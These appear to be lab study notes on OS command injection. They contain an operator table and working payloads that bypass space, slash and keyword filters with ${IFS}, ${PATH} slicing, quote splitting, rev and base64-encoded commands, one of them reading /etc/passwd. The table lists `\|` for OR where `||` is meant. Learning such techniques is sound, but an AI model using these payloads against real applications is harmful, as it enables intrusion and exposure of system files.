
| **Injection Operator** | **Injection Character** | **URL-Encoded Character** | **Executed Command**                       |
| ---------------------- | ----------------------- | ------------------------- | ------------------------------------------ |
| Semicolon              | `;`                     | `%3b`                     | Both                                       |
| New Line               | `\n`                    | `%0a`                     | Both                                       |
| Background             | `&`                     | `%26`                     | Both (second output generally shown first) |
| Pipe                   | `\|`                    | `%7c`                     | Both (only second output is shown)         |
| AND                    | `&&`                    | `%26%26`                  | Both (only if first succeeds)              |
| OR                     | `\|`                    | `%7c%7c`                  | Second (only if first fails)               |
| Sub-Shell              | ` `` `                  | `%60%60`                  | Both **(Linux-only)**                      |
| Sub-Shell              | `$()`                   | `%24%28%29`               | Both **(Linux-only)**                      |


#### CMDS
|whoami
127.0.0.1%0a
```
127.0.0.1${LS_COLORS:10:1}%0a{ls,-la}${IFS}${PATH:0:1}home
127.0.0.1${LS_COLORS:10:1}%0als${IFS}-la${IFS}${PATH:0:1}home
```

```
127.0.0.1${LS_COLORS:10:1}%0a'c'a't'${IFS}${PATH:0:1}home${PATH:0:1}1nj3c70r${PATH:0:1}flag.txt
```

```
127.0.0.1${LS_COLORS:10:1}%0a$(rev<<<'hsab')<<<$($(rev<<<'46esab')${IFS}-d<<<ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDE=)
```




#### Bypassing Space
%09 (tabs)
${IFS}
{ls,-la}

#### Bypassing Other Blacklisted Character
We need to bypass / \ bcs we will be moving between directories.

Linux:
We can use ${PATH} variable for this bypass.
-${VARIABLE:START:LENGTH}
-${PATH:0:1} == It will take only one character meaning / 
-${LS_COLORS:10:1} == Gives ;
-We can also use character shifting tecnique.

#### Commands Bypass
Sometimes even "whoami" would be blocked.
We can do is use 
==🟡NUMBER OF QUOTES MUST BE EVEN==
w'h'o'am'i


We can also do
echo 'whoami' | rev == in linux
then $(rev<<<'iamohw')


Also
echo -n 'cat /etc/passwd' | base64
Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==
Then in our payload
bash<<<$(base64${IFS}-d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)

---Task
Find the output of the following command using one of the techniques you learned in this section: find /usr/share/ | grep root | grep mysql | tail -n 1

First Using the rev function
```
1 n- liat | lqsym perg | toor perg | /erahs/rsu/
```

```
127.0.0.1${LS_COLORS:10:1}%0a$(rev<<<'hsab')<<<$($(rev<<<'46esab')${IFS}-d<<<ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDE=)
```
